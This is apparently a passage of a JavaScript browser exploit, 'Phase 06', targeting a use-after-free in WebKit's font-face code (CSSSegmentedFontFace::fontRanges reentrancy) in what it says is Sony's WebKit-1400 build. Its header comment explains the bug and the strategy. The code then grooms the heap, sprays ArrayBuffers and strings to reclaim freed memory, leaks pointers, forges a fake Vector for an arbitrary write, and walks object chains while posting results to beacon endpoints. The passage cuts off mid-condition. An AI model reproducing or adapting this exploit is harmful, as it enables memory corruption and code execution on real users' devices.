/*
 * Phase 06 — CSSSegmentedFontFace::fontRanges() reentrancy UAF.
 *
 * Upstream fix 425cd4e565 is absent from Sony's WebKit-1400 source:
 * fontRanges() takes a reference into m_cache's bucket array and then calls
 * CSSFontAccessor::font(), which for a local() source completes synchronously
 * and resolves FontFace.loaded. A FontFace.prototype.then getter re-enters
 * fontRanges() at distinct sizes, rehashes m_cache, and frees the bucket array
 * the outer frame is still writing into.
 *
 * Canvas font-size is given as percentages: Style::resolveForFontRaw()'s px
 * branch eagerly calls metricsOfPrimaryFont() (re-entering the same 10px
 * fontRanges() on a detached canvas), while the percent branch only computes
 * the size. The outer 100% request is 10px; nested requests step 11..50px.
 *
 * document.fonts.check() with unique font-selection requests creates extra
 * CSSSegmentedFontFace clients on the face without loading it; this changes
 * WeakHashSet capacity/order so CSSFontFaceSet can precede FontFace when
 * CSSFontFace::setStatus(Success) iterates clients after the nested reentry.
 *
 * A crash before the verdict makes the guide reload the page every ~3s and
 * eventually exhausts console memory. The one-shot guard (localStorage +
 * cookie keyed to the station-run nonce) makes reloads settle instead of
 * firing again; restart the station to get a fresh nonce and retry.
 *
 * reclaim: sprays ArrayBuffer(848) right after the nested 5th request frees
 * the 8-bucket HashTable and scans for the Range the outer appendFont writes
 * through the dangling FontRanges reference. That yields the ArrayBuffer
 * backing-store address and the CSSFontAccessor pointer.
 *
 * awtest: after the reclaim leak, runs a second independent family through
 * the same reentry, but fills every candidate FontRanges slot in the sprayed
 * buffer with a fake Vector<Range,1> {m_buffer = leaked_base + 552,
 * m_capacity = 1, m_size = 0}. The outer appendFont then writes the 16-byte
 * Range {from, to, accessor*} to that address and the result is read back
 * through the stage-1 ArrayBuffer to verify a controlled arbitrary write.
 */
(function () {
  'use strict';
  function b(tag, data) {
    window.recon_beacon('/beacon/' + tag, data);
  }
  var syncseq = 0;
  function sb(tag, data) {
    syncseq++;
    var url =
      '/beacon/' +
      tag +
      '?run=' +
      encodeURIComponent(window.RC.run || 'local') +
      '&seq=' +
      (1000 + syncseq) +
      '&phase=' +
      encodeURIComponent(window.RC.phase || '06_fontseg') +
      '&variant=' +
      encodeURIComponent(window.RC.variant || 'exact');
    try {
      var xhr = new XMLHttpRequest();
      xhr.open('POST', url, false);
      xhr.send(String(data));
      return true;
    } catch (error) {
      b(tag, data);
      return false;
    }
  }
  function oneshot(tag) {
    var nonce = String(window.RC.nonce || 'none');
    var key = 'rc_oneshot_' + tag;
    var seen = '';
    try {
      seen = localStorage.getItem(key) || '';
    } catch (e) {}
    if (!seen) {
      try {
        var match = new RegExp('(?:^|; )' + key + '=([^;]+)').exec(document.cookie || '');
        if (match) seen = decodeURIComponent(match[1]);
      } catch (e2) {}
    }
    if (seen === nonce) return false;
    try {
      localStorage.setItem(key, nonce);
    } catch (e3) {}
    try {
      document.cookie = key + '=' + encodeURIComponent(nonce) + '; path=/; max-age=300';
    } catch (e4) {}
    return true;
  }

  var variant = window.RC.variant || 'exact';
  var groomCount = Number(window.RC.groomCount || 0) | 0;
  var sprayCount = Number(window.RC.sprayCount || 0) | 0;
  var sprayAt = Number(window.RC.sprayAt == null ? 4 : window.RC.sprayAt) | 0;
  var sprayed = 0;
  var stage = 0;
  var stage1Buffers = null;
  var stage1Strings = null;
  var stage2Buffers = null;
  var stage2TargetLo = 0;
  var stage2TargetHi = 0;
  var VALUE_OFFSETS = [88, 192, 296, 400, 504, 608, 712, 816];
  var WRITE_OFFSET = 552;
  var STRING_BODY_LEN = 824;
  var stringZeros = new Array(STRING_BODY_LEN);
  for (var z = 0; z < STRING_BODY_LEN; z++) stringZeros[z] = 0;

  function hex32(v) {
    var s = (v >>> 0).toString(16);
    return '00000000'.slice(s.length) + s;
  }

  function addWords(lo, hi, delta) {
    var sum = (lo >>> 0) + delta;
    return [(sum >>> 0), ((hi >>> 0) + (sum > 0xffffffff ? 1 : 0)) >>> 0];
  }

  function allocateSpray(count, targetLo, targetHi, fake, cap) {
    var bufs = new Array(count);
    for (var i = 0; i < count; i++) bufs[i] = new ArrayBuffer(848);
    if (!fake) return bufs;
    var capacity = cap || 1;
    for (var j = 0; j < count; j++) {
      var u = new Uint32Array(bufs[j]);
      for (var bi = 0; bi < VALUE_OFFSETS.length; bi++) {
        var o = VALUE_OFFSETS[bi] >>> 2;
        u[o] = targetLo;
        u[o + 1] = targetHi;
        u[o + 2] = capacity;
        u[o + 3] = 0;
      }
    }
    return bufs;
  }

  function allocateStringSpray(count) {
    var strings = new Array(count);
    for (var i = 0; i < count; i++)
      strings[i] = String.fromCharCode.apply(null, stringZeros);
    return strings;
  }

  function stringWord(s, byteOff) {
    // LChar tailOffset is 20 (offsetof(hashAndFlags) + 4), not sizeof(StringImpl).
    var c = byteOff - 20;
    if (c < 0 || c + 3 >= STRING_BODY_LEN) return 0;
    return (
      (s.charCodeAt(c) |
        (s.charCodeAt(c + 1) << 8) |
        (s.charCodeAt(c + 2) << 16) |
        (s.charCodeAt(c + 3) << 24)) >>>
      0
    );
  }

  function scanStrings(spray, tag, report) {
    var result = {
      hits: 0,
      index: -1,
      bucket: -1,
      off: -1,
      selfLo: 0,
      selfHi: 0,
      from: 0,
      to: 0,
      accLo: 0,
      accHi: 0,
    };
    if (!spray) {
      if (report) sb(tag, 'strings=none');
      return result;
    }
    var hitLine = '';
    for (var i = 0; i < spray.length; i++) {
      var s = spray[i];
      for (var bi = 0; bi < VALUE_OFFSETS.length; bi++) {
        var off = VALUE_OFFSETS[bi];
        var capChar = off - 12;
        if (
          capChar >= 0 &&
          capChar + 7 < STRING_BODY_LEN &&
          s.charCodeAt(capChar) === 1 &&
          s.charCodeAt(capChar + 1) === 0 &&
          s.charCodeAt(capChar + 2) === 0 &&
          s.charCodeAt(capChar + 3) === 0 &&
          s.charCodeAt(capChar + 4) === 1 &&
          s.charCodeAt(capChar + 5) === 0 &&
          s.charCodeAt(capChar + 6) === 0 &&
          s.charCodeAt(capChar + 7) === 0
        ) {
          var bufLo = stringWord(s, off);
          var bufHi = stringWord(s, off + 4);
          var accLo = stringWord(s, off + 24);
          var accHi = stringWord(s, off + 28);
          if (accLo !== 0 && off + 28 - 20 >= STRING_BODY_LEN) accHi = 0x10;
          if ((bufLo === 0 && bufHi === 0) || (accLo === 0 && accHi === 0)) continue;
          result.hits++;
          if (result.index < 0) {
            var inlineOffset = off + 16;
            var borrow = bufLo < inlineOffset ? 1 : 0;
            result.index = i;
            result.bucket = bi;
            result.off = off;
            result.selfLo = (bufLo - inlineOffset) >>> 0;
            result.selfHi = (bufHi - borrow) >>> 0;
            result.from = stringWord(s, off + 16);
            result.to = stringWord(s, off + 20);
            result.accLo = accLo;
            result.accHi = accHi;
            hitLine =
              'idx=' +
              i +
              '|bucket=' +
              bi +
              '|off=' +
              off +
              '|self_lo=' +
              hex32(result.selfLo) +
              '|self_hi=' +
              hex32(result.selfHi) +
              '|from=' +
              hex32(result.from) +
              '|to=' +
              hex32(result.to) +
              '|acc_lo=' +
              hex32(result.accLo) +
              '|acc_hi=' +
              hex32(result.accHi);
          }
        }
      }
    }
    if (report) {
      sb(tag, 'strings=' + spray.length + '|hits=' + result.hits);
      if (hitLine) sb('FONTSEG_SRECLAIM', hitLine);
    }
    return result;
  }

  function scanBuffers(spray, tag, report) {
    var result = {
      hits: 0,
      nonzero: 0,
      firstNz: '',
      index: -1,
      bucket: -1,
      off: -1,
      selfLo: 0,
      selfHi: 0,
      baseLo: 0,
      baseHi: 0,
      from: 0,
      to: 0,
      accLo: 0,
      accHi: 0,
    };
    if (!spray) {
      if (report) sb(tag, 'spray=none');
      return result;
    }
    var hitLine = '';
    var hitWords = null;
    for (var i = 0; i < spray.length; i++) {
      var u = new Uint32Array(spray[i]);
      var any = false;
      for (var w = 0; w < u.length; w++) {
        if (u[w] !== 0) {
          any = true;
          break;
        }
      }
      if (any) {
        result.nonzero++;
        if (!result.firstNz) {
          var parts = [];
          for (var j = 0; j < u.length && parts.length < 16; j++) {
            if (u[j] !== 0) parts.push(j * 4 + ':' + hex32(u[j]));
          }
          result.firstNz = 'idx=' + i + '|words=' + parts.join(',');
        }
      }
      for (var bi = 0; bi < VALUE_OFFSETS.length; bi++) {
        var o = VALUE_OFFSETS[bi] >>> 2;
        if (
          u[o + 2] === 1 &&
          u[o + 3] === 1 &&
          (u[o + 4] !== 0 || u[o + 5] !== 0) &&
          (u[o + 6] !== 0 || u[o + 7] !== 0)
        ) {
          result.hits++;
          if (result.index < 0) {
            var selfLo = u[o];
            var selfHi = u[o + 1];
            var inlineOffset = VALUE_OFFSETS[bi] + 16;
            var borrow = selfLo < inlineOffset ? 1 : 0;
            result.index = i;
            result.bucket = bi;
            result.off = VALUE_OFFSETS[bi];
            result.selfLo = selfLo;
            result.selfHi = selfHi;
            result.baseLo = (selfLo - inlineOffset) >>> 0;
            result.baseHi = (selfHi - borrow) >>> 0;
            result.from = u[o + 4];
            result.to = u[o + 5];
            result.accLo = u[o + 6];
            result.accHi = u[o + 7];
            hitLine =
              'idx=' +
              i +
              '|bucket=' +
              bi +
              '|off=' +
              VALUE_OFFSETS[bi] +
              '|self_lo=' +
              hex32(selfLo) +
              '|self_hi=' +
              hex32(selfHi) +
              '|base_lo=' +
              hex32(result.baseLo) +
              '|base_hi=' +
              hex32(result.baseHi) +
              '|from=' +
              hex32(result.from) +
              '|to=' +
              hex32(result.to) +
              '|acc_lo=' +
              hex32(result.accLo) +
              '|acc_hi=' +
              hex32(result.accHi);
            hitWords = [];
            for (var k = 0; k < 8; k++) hitWords.push(hex32(u[o + k]));
          }
        }
      }
    }
    if (report) {
      sb(
        tag,
        'bufs=' +
          spray.length +
          '|hits=' +
          result.hits +
          '|nonzero=' +
          result.nonzero +
          '|first=' +
          result.firstNz,
      );
      if (hitLine) {
        sb('FONTSEG_RECLAIM', hitLine);
        sb('FONTSEG_RECLAIM_WORDS', hitWords.join('/'));
      }
    }
    return result;
  }

  b(
    'PHASE_START',
    'phase=06_fontseg|variant=' +
      variant +
      '|groom=' +
      groomCount +
      '|spray=' +
      sprayCount +
      '|sprayAt=' +
      sprayAt,
  );
  if (!(window.RC && window.RC.fastStages) && !oneshot('06_fontseg')) {
    sb('FONTSEG_SKIP', 'oneshot|nonce=' + String(window.RC.nonce || 'none'));
    window.settle('RECON_FONTSEG_SKIPPED', true);
    return;
  }
  setTimeout(function () {
    window.settle('RECON_FONTSEG_DONE', true);
  }, 15000);

  if (variant === 'sread2') {
    var sr = {
      stage: 0, family: '', mode: '', targetLo: 0, targetHi: 0, cap: 1,
      armed: false, reentered: false, hits: 0, reentries: 0, sprayed: 0,
      sprays: {}, strings: {},
    };
    var MAGIC_A = 0x13572468;
    var MAGIC_B = 0x24681357;
    var MAGIC_C = 0x31415926;
    var TARGET_GROUPS = 4;
    var targetViews = [];
    window.__rcTarget = { views: targetViews, arrs: [] };
    window.__rcKeep = window.__rcKeep || [];
    for (var tg = 0; tg < TARGET_GROUPS; tg++) {
      var tbuf = new ArrayBuffer(64);
      var tview = new Uint8Array(tbuf);
      targetViews.push(tview);
      window.__rcKeep.push(tbuf);
      window.__rcKeep.push(tview);
      for (var earlyI = 0; earlyI < 420; earlyI++) {
        var arrId = window.__rcTarget.arrs.length;
        var earlyArr = new Array(6);
        earlyArr[0] = MAGIC_A;
        earlyArr[1] = tview;
        earlyArr[2] = MAGIC_B;
        earlyArr[3] = MAGIC_C;
        earlyArr[4] = tg;
        earlyArr[5] = arrId;
        window.__rcTarget.arrs.push(earlyArr);
      }
      for (var earlyJ = 0; earlyJ < 85; earlyJ++) {
        var larrId = window.__rcTarget.arrs.length;
        var largeArr = new Array(105);
        for (var largeK = 0; largeK < 105; largeK++) largeArr[largeK] = MAGIC_B;
        largeArr[0] = MAGIC_A;
        largeArr[1] = tview;
        largeArr[2] = MAGIC_B;
        largeArr[3] = MAGIC_C;
        largeArr[4] = tg;
        largeArr[5] = larrId;
        window.__rcTarget.arrs.push(largeArr);
      }
    }
    var targetView = targetViews[0];
    function sr2Nested(family, mode, st) {
      for (var sizeIndex = 0; sizeIndex < 40; sizeIndex++) {
        var canvas = document.createElement('canvas');
        canvas.width = 10;
        canvas.height = 10;
        var context = canvas.getContext('2d');
        if (!context) break;
        context.font = 110 + sizeIndex * 10 + '% ' + family;
        var width = context.measureText('a').width;
        sr.reentries++;
        if (sprayCount > 0 && sizeIndex === sprayAt) {
          if (mode === 'fake')
            sr.sprays[st] = allocateSpray(sprayCount, sr.targetLo, sr.targetHi, true, sr.cap);
          else if (mode === 'strings')
            sr.strings[st] = allocateStringSpray(sprayCount);
          else
            sr.sprays[st] = allocateSpray(sprayCount, 0, 0, false);
          sr.sprayed = sprayCount;
          break;
        }
      }
    }
    Object.defineProperty(FontFace.prototype, 'then', {
      configurable: true,
      get: function () {
        if (!sr.armed) return undefined;
        if (sr.reentered) {
          sr.hits++;
          return undefined;
        }
        sr.reentered = true;
        sr.hits++;
        sb('FONTSEG_THEN', 'hits=' + sr.hits + '|stage=' + sr.stage + '|variant=sread2');
        try {
          sr2Nested(sr.family, sr.mode, sr.stage);
        } catch (error) {
          sb(
            'FONTSEG_REENTER_ERR',
            'stage=' +
              sr.stage +
              '|name=' +
              encodeURIComponent(error.name) +
              '|msg=' +
              encodeURIComponent(String(error.message || '').slice(0, 120)),
          );
        }
        sr.reentered = false;
        return undefined;
      },
    });
    function sr2Trigger(stageNum, family, mode, targetLo, targetHi, cap) {
      sr.stage = stageNum;
      sr.family = family;
      sr.mode = mode;
      sr.targetLo = targetLo || 0;
      sr.targetHi = targetHi || 0;
      sr.cap = cap || 1;
      sr.reentered = false;
      sr.hits = 0;
      sr.reentries = 0;
      sr.sprayed = 0;
      var c = document.createElement('canvas');
      c.width = 10;
      c.height = 10;
      var context = c.getContext('2d');
      sr.armed = true;
      context.font = '100% ' + family;
      var width = context.measureText('a').width;
      sr.armed = false;
      return width;
    }
    function sr2HookFace(f) {
      if (!f) return;
      window.__rcKeep.push(f);
      try {
        var loaded = f.loaded;
        if (loaded) {
          window.__rcKeep.push(loaded);
          try {
            loaded.__rcv = targetView;
          } catch (expErr) {}
        }
      } catch (e) {}
    }
    function sr2CSSFace(family, ranges) {
      var style = document.createElement('style');
      style.textContent =
        "@font-face{font-family:'" +
        family +
        "';src:local(Arial)" +
        (ranges ? ';unicode-range:' + ranges : '') +
        '}';
      (document.head || document.documentElement).appendChild(style);
      var iterator = document.fonts[Symbol.iterator]();
      for (var step = iterator.next(); !step.done; step = iterator.next()) sr2HookFace(step.value);
    }
    function sr2Sub(lo, hi, delta) {
      var d = delta >>> 0;
      var nlo = ((lo >>> 0) - d) >>> 0;
      var borrow = (lo >>> 0) < d ? 1 : 0;
      return [nlo, ((hi >>> 0) - borrow) >>> 0];
    }
    function sr2Byte(s, off) {
      return s.charCodeAt(off) & 255;
    }
    function sr2Raw32(s, off) {
      return (
        (s.charCodeAt(off) |
          (s.charCodeAt(off + 1) << 8) |
          (s.charCodeAt(off + 2) << 16) |
          (s.charCodeAt(off + 3) << 24)) >>>
        0
      );
    }
    var magicSeen = {};
    var magicCount = 0;
    function sr2FindMarker(s, marker, limit) {
      magicSeen = {};
      magicCount = 0;
      for (var off = 0; off < limit; off += 8) {
        var first = s.charCodeAt(off) & 255;
        if (
          first === 0x68 &&
          off + 48 <= limit &&
          (s.charCodeAt(off + 4) & 255) === 0x00 &&
          (s.charCodeAt(off + 5) & 255) === 0x00 &&
          (s.charCodeAt(off + 6) & 255) === 0xfe &&
          (s.charCodeAt(off + 7) & 255) === 0xff
        ) {
          if (
            sr2Raw32(s, off) === MAGIC_A &&
            sr2Raw32(s, off + 16) === MAGIC_B &&
            sr2Raw32(s, off + 20) === 0xfffe0000 &&
            sr2Raw32(s, off + 24) === MAGIC_C &&
            sr2Raw32(s, off + 28) === 0xfffe0000 &&
            sr2Raw32(s, off + 36) === 0xfffe0000
          ) {
            var gid = sr2Raw32(s, off + 32);
            if (gid < TARGET_GROUPS) {
              magicCount++;
              if (magicSeen[gid] === undefined) {
                magicSeen[gid] = {
                  gid: gid,
                  lo: sr2Raw32(s, off + 8),
                  hi: sr2Raw32(s, off + 12),
                  hitOff: off,
                  arrId: sr2Raw32(s, off + 40),
                  count: 1,
                };
              } else {
                magicSeen[gid].count++;
              }
            }
          }
        }
        if (first !== marker[0]) continue;
        if (sr2Byte(s, off + 1) !== marker[1]) continue;
        if (sr2Byte(s, off + 2) !== marker[2]) continue;
        if (sr2Byte(s, off + 3) !== marker[3]) continue;
        var ok = true;
        for (var k = 4; k < 16; k++) {
          if (sr2Byte(s, off + k) !== marker[k]) {
            ok = false;
            break;
          }
        }
        if (ok) return off;
      }
      return -1;
    }
    var winLo = 0;
    var winHi = 0;
    var winSize = 0;
    function sr2Ptr(lo, hi) {
      return hex32(lo) + ':' + hex32(hi);
    }
    function sr2Off(lo, hi, len) {
      lo = lo >>> 0;
      hi = hi >>> 0;
      var wl = winLo >>> 0;
      var wh = winHi >>> 0;
      if (hi < wh) return -1;
      var dlo = (lo - wl) >>> 0;
      var borrow = lo < wl ? 1 : 0;
      var dhi = (hi - wh - borrow) >>> 0;
      if (dhi !== 0) return -1;
      if (dlo + (len || 1) > winSize) return -1;
      return dlo;
    }
    function sr2R8(off) {
      return hitStr.charCodeAt(off) & 255;
    }
    function sr2R32(off) {
      if (off < 0 || off + 4 > winSize) return 0;
      return (
        (sr2R8(off) |
          (sr2R8(off + 1) << 8) |
          (sr2R8(off + 2) << 16) |
          (sr2R8(off + 3) << 24)) >>>
        0
      );
    }
    function sr2R64(off) {
      if (off < 0 || off + 8 > winSize) return [0, 0];
      return [sr2R32(off), sr2R32(off + 4)];
    }
    function sr2Dump(tag, lo, hi, len) {
      var base = sr2Off(lo, hi, len);
      if (base < 0) {
        sb(tag, 'bad=1|ptr=' + sr2Ptr(lo, hi) + '|len=' + len);
        return false;
      }
      for (var o = 0; o < len; o += 64) {
        var n = Math.min(64, len - o);
        var h = '';
        for (var i = 0; i < n; i++) {
          var bs = sr2R8(base + o + i).toString(16);
          h += bs.length < 2 ? '0' + bs : bs;
        }
        sb(tag, 'ptr=' + sr2Ptr(lo, hi) + '|off=' + o + '|hex=' + h);
      }
      return true;
    }
    function sr2ChainFail(stage, lo, hi, reason) {
      sb(
        'FONTSEG_S2_CHAIN',
        'ok=0|stage=' + stage + '|reason=' + reason + '|ptr=' + sr2Ptr(lo, hi),
      );
    }
    function sr2AddrVal(lo, hi) {
      return (hi >>> 0) * 4294967296 + (lo >>> 0);
    }
    function sr2AnalyzeMagic(label) {
      var list = [];
      for (var gid in magicSeen) {
        if (Object.prototype.hasOwnProperty.call(magicSeen, gid)) list.push(magicSeen[gid]);
      }
      list.sort(function (a, b) {
        return a.gid - b.gid;
      });
      var lens = null;
      var maxv = null;
      var listStr = [];
      for (var j = 0; j < list.length; j++) {
        var e = list[j];
        var val = sr2AddrVal(e.lo, e.hi);
        if (!lens || val < sr2AddrVal(lens.lo, lens.hi)) lens = e;
        if (!maxv || val > sr2AddrVal(maxv.lo, maxv.hi)) maxv = e;
        if (listStr.length < 40) {
          listStr.push(
            e.gid + ':' + sr2Ptr(e.lo, e.hi) + ':c' + e.count + ':h' + e.hitOff + ':a' + e.arrId,
          );
        }
      }
      sb(
        'FONTSEG_S2_VIEWMAP',
        'who=' + label +
          '|groups=' + list.length +
          '|hits=' + magicCount +
          '|lens=' + (lens ? lens.gid + ':' + sr2Ptr(lens.lo, lens.hi) : 'none') +
          '|max=' + (maxv ? maxv.gid + ':' + sr2Ptr(maxv.lo, maxv.hi) : 'none'),
      );
      if (listStr.length) sb('FONTSEG_S2_VIEWLIST', 'who=' + label + '|' + listStr.join(';').slice(0, 1400));
      if (!lens) return null;
      return { lens: lens, max: maxv, groups: list, seen: magicSeen };
    }
    function sr2WalkChain(label, accLo, accHi) {
      var accOff = sr2Off(accLo, accHi, 64);
      sb('FONTSEG_S2_PTR', 'who=' + label + '|name=acc|ptr=' + sr2Ptr(accLo, accHi) + '|off=' + accOff);
      if (accOff < 0) return null;
      var facePtr = sr2R64(accOff + 32);
      var faceOff = sr2Off(facePtr[0], facePtr[1], 136);
      sb('FONTSEG_S2_PTR', 'who=' + label + '|name=face|ptr=' + sr2Ptr(facePtr[0], facePtr[1]) + '|off=' + faceOff);
      if (faceOff < 0) return null;
      sr2Dump('FONTSEG_S2_FACEDUMP', facePtr[0], facePtr[1], 136);
      var tablePtr = sr2R64(faceOff + 88);
      var weakPtr = sr2R64(faceOff + 104);
      var faceStatus = sr2R8(faceOff + 130);
      sb(
        'FONTSEG_S2_FACE',
        'who=' + label +
          '|refc=' + sr2R32(faceOff) +
          '|table=' + sr2Ptr(tablePtr[0], tablePtr[1]) +
          '|opc=' + sr2R32(faceOff + 96) +
          '|weak=' + sr2Ptr(weakPtr[0], weakPtr[1]) +
          '|status=' + faceStatus,
      );
      var tableOff = sr2Off(tablePtr[0], tablePtr[1], 1);
      if (tableOff >= 16) {
        sb(
          'FONTSEG_S2_TABLE',
          'who=' + label +
            '|off=' + tableOff +
            '|deleted=' + sr2R32(tableOff - 16) +
            '|key=' + sr2R32(tableOff - 12) +
            '|mask=' + sr2R32(tableOff - 8) +
            '|size=' + sr2R32(tableOff - 4),
        );
      } else {
        sb('FONTSEG_S2_TABLE', 'who=' + label + '|outside=1|off=' + tableOff);
      }
      var weakOff = sr2Off(weakPtr[0], weakPtr[1], 16);
      sb('FONTSEG_S2_PTR', 'who=' + label + '|name=weakimpl|ptr=' + sr2Ptr(weakPtr[0], weakPtr[1]) + '|off=' + weakOff);
      if (weakOff < 0) {
        sr2ChainFail(label + '_weakimpl', weakPtr[0], weakPtr[1], 'outside_window');
        return null;
      }
      sr2Dump('FONTSEG_S2_WEAKDUMP', weakPtr[0], weakPtr[1], 16);
      var fontFacePtr = sr2R64(weakOff + 8);
      sb(
        'FONTSEG_S2_WEAK',
        'who=' + label + '|refc=' + sr2R32(weakOff) + '|fontface=' + sr2Ptr(fontFacePtr[0], fontFacePtr[1]),
      );
      var ffOff = sr2Off(fontFacePtr[0], fontFacePtr[1], 72);
      sb('FONTSEG_S2_PTR', 'who=' + label + '|name=fontface|ptr=' + sr2Ptr(fontFacePtr[0], fontFacePtr[1]) + '|off=' + ffOff);
      if (ffOff < 0) {
        sr2ChainFail(label + '_fontface', fontFacePtr[0], fontFacePtr[1], 'outside_window');
        return null;
      }
      sr2Dump('FONTSEG_S2_FFDUMP', fontFacePtr[0], fontFacePtr[1], 72);
      var backingPtr = sr2R64(ffOff + 48);
      var loadedPtr = sr2R64(ffOff + 56);
      var backMatch = backingPtr[0] === facePtr[0] && backingPtr[1] === facePtr[1];
      sb(
        'FONTSEG_S2_FF',
        'who=' + label +
          '|back_match=' + (backMatch ? 1 : 0) +
          '|backing=' + sr2Ptr(backingPtr[0], backingPtr[1]) +
          '|loaded=' + sr2Ptr(loadedPtr[0], loadedPtr[1]) +
          '|refc=' + sr2R32(ffOff + 24) +
          '|mayLoaded=' + sr2R8(ffOff + 64),
      );
      if (!backMatch) {
        sr2ChainFail(label + '_fontface', fontFacePtr[0], fontFacePtr[1], 'backing_mismatch');
        return null;
      }
      var lpOff = sr2Off(loadedPtr[0], loadedPtr[1], 96);
      sb('FONTSEG_S2_PTR', 'who=' + label + '|name=loaded|ptr=' + sr2Ptr(loadedPtr[0], loadedPtr[1]) + '|off=' + lpOff);
      if (lpOff < 0) {
        sr2ChainFail(label + '_loaded', loadedPtr[0], loadedPtr[1], 'outside_window');
        return null;
      }
      sr2Dump('FONTSEG_S2_LPDUMP', loadedPtr[0], loadedPtr[1], 96);
      var vecOff = -1;
      var vecInline = false;
      var vecBuf = [0, 0];
      var vecCap = 0;
      var vecCnt = 0;
      for (var vo = 8; vo <= 64; vo += 8) {
        if (lpOff + vo + 16 > winSize) break;
        var vb = sr2R64(lpOff + vo);
        var vcap = sr2R32(lpOff + vo + 8);
        var vcnt = sr2R32(lpOff + vo + 12);
        if (vcnt !== 1 || vcap < 1 || vcap > 8 || sr2Off(vb[0], vb[1], 8) < 0) continue;
        var inlinePtr = addWords(loadedPtr[0], loadedPtr[1], vo + 16);
        if (vb[0] === inlinePtr[0] && vb[1] === inlinePtr[1]) {
          vecOff = vo;
          vecInline = true;
          vecBuf = vb;
          vecCap = vcap;
          vecCnt = vcnt;
          break;
        }
        if (vecOff < 0) {
          vecOff = vo;
          vecBuf = vb;
          vecCap = vcap;
          vecCnt = vcnt;
        }
      }
      if (vecOff < 0) {
        sr2ChainFail(label + '_loaded', loadedPtr[0], loadedPtr[1], 'vector_not_found');
        return null;
      }
      sb(
        'FONTSEG_S2_VEC',
        'who=' + label +
          '|off=' + vecOff +
          '|inline=' + (vecInline ? 1 : 0) +
          '|buf=' + sr2Ptr(vecBuf[0], vecBuf[1]) +
          '|cap=' + vecCap +
          '|cnt=' + vecCnt,
      );
      var vecBufOff = sr2Off(vecBuf[0], vecBuf[1], 8);
      var deferredPtr = sr2R64(vecBufOff);
      var dpOff = sr2Off(deferredPtr[0], deferredPtr[1], 48);
      sb('FONTSEG_S2_PTR', 'who=' + label + '|name=deferred|ptr=' + sr2Ptr(deferredPtr[0], deferredPtr[1]) + '|off=' + dpOff);
      if (dpOff < 0) {
        sr2ChainFail(label + '_deferred', deferredPtr[0], deferredPtr[1], 'outside_window');
        return null;
      }
      sr2Dump('FONTSEG_S2_DPDUMP', deferredPtr[0], deferredPtr[1], 48);
      var guardedPtr = sr2R64(dpOff + 24);
      var globalPtr = sr2R64(dpOff + 32);
      sb(
        'FONTSEG_S2_DP',
        'who=' + label +
          '|vptr=' + sr2Ptr(sr2R32(dpOff), sr2R32(dpOff + 4)) +
          '|ctx=' + sr2Ptr(sr2R32(dpOff + 8), sr2R32(dpOff + 12)) +
          '|refc=' + sr2R32(dpOff + 16) +
          '|guarded=' + sr2Ptr(guardedPtr[0], guardedPtr[1]) +
          '|global=' + sr2Ptr(globalPtr[0], globalPtr[1]) +
          '|mode=' + sr2R32(dpOff + 40) +
          '|abort=' + sr2R8(dpOff + 44),
      );
      var gwOff = sr2Off(guardedPtr[0], guardedPtr[1], 24);
      sb('FONTSEG_S2_PTR', 'who=' + label + '|name=guardweak|ptr=' + sr2Ptr(guardedPtr[0], guardedPtr[1]) + '|off=' + gwOff);
      if (gwOff < 0) {
        sr2ChainFail(label + '_guardweak', guardedPtr[0], guardedPtr[1], 'outside_window');
        return null;
      }
      sr2Dump('FONTSEG_S2_GWDUMP', guardedPtr[0], guardedPtr[1], 24);
      var promisePtr = sr2R64(gwOff);
      var ownerPtr = sr2R64(gwOff + 8);
      var ctxPtr = sr2R64(gwOff + 16);
      var promiseOff = sr2Off(promisePtr[0], promisePtr[1], 32);
      sb(
        'FONTSEG_S2_PROMISE',
        'who=' + label +
          '|cell=' + sr2Ptr(promisePtr[0], promisePtr[1]) +
          '|inwin=' + (promiseOff >= 0 ? 1 : 0) +
          '|off=' + promiseOff +
          '|owner=' + sr2Ptr(ownerPtr[0], ownerPtr[1]) +
          '|ctx=' + sr2Ptr(ctxPtr[0], ctxPtr[1]),
      );
      if (promiseOff < 0) {
        sr2ChainFail(label + '_promise', promisePtr[0], promisePtr[1], 'outside_window');
        return null;
      }
      sr2Dump('FONTSEG_S2_PROMDUMP', promisePtr[0], promisePtr[1], 32);
      var butterflyPtr = sr2R64(promiseOff + 8);
      var butterflyOff = sr2Off(butterflyPtr[0], butterflyPtr[1], 1);
      sb(
        'FONTSEG_S2_BUTTERFLY',
        'who=' + label +
          '|ptr=' + sr2Ptr(butterflyPtr[0], butterflyPtr[1]) +
          '|inwin=' + (butterflyOff >= 0 ? 1 : 0) +
          '|off=' + butterflyOff +
          '|struct=' + sr2Ptr(sr2R32(promiseOff), sr2R32(promiseOff + 4)) +
          '|field0=' + sr2Ptr(sr2R32(promiseOff + 16), sr2R32(promiseOff + 20)) +
          '|field1=' + sr2Ptr(sr2R32(promiseOff + 24), sr2R32(promiseOff + 28)),
      );
      if (butterflyOff < 0) {
        sr2ChainFail(label + '_butterfly', butterflyPtr[0], butterflyPtr[1], 'outside_window');
        return null;
      }
      var slot0 = butterflyOff >= 16 ? sr2R64(butterflyOff - 16) : [0, 0];
      var slot0Off = sr2Off(slot0[0], slot0[1], 48);
      sb(
        'FONTSEG_S2_SLOT0',
        'who=' + label +
          '|ptr=' + sr2Ptr(slot0[0], slot0[1]) +
          '|inwin=' + (slot0Off >= 0 ? 1 : 0),
      );
      var scanStart = butterflyOff - 64;
      if (scanStart < 0) scanStart = 0;
      scanStart &= ~7;
      var scanEnd = butterflyOff + 64;
      if (scanEnd + 8 > winSize) scanEnd = winSize - 8;
      var candTotal = 0;
      var candLines = [];
      var foundView = null;
      var viewOff = -1;
      for (var so = scanStart; so + 8 <= scanEnd; so += 8) {
        var clo = sr2R32(so);
        var chi = sr2R32(so + 4);
        if ((clo === 0 && chi === 0) || chi === 0 || chi > 0xffff) continue;
        if ((clo & 0xf) !== 0) continue;
        candTotal++;
        var rel = so - butterflyOff;
        var co = sr2Off(clo, chi, 48);
        var line = 'rel=' + rel + '|ptr=' + sr2Ptr(clo, chi) + '|inwin=' + (co >= 0 ? 1 : 0);
        if (co >= 0) {
          var v0 = sr2R64(co + 16);
          var l0 = sr2R64(co + 24);
          var b0 = sr2R64(co + 32);
          var md = sr2R8(co + 40);
          line +=
            '|vec=' + sr2Ptr(v0[0], v0[1]) +
            '|len=' + sr2Ptr(l0[0], l0[1]) +
            '|bo=' + sr2Ptr(b0[0], b0[1]) +
            '|mode=' + md;
          if (
            md === 0x58 &&
            ((l0[0] === 0x40 && l0[1] === 0 && b0[0] === 0 && b0[1] === 0) ||
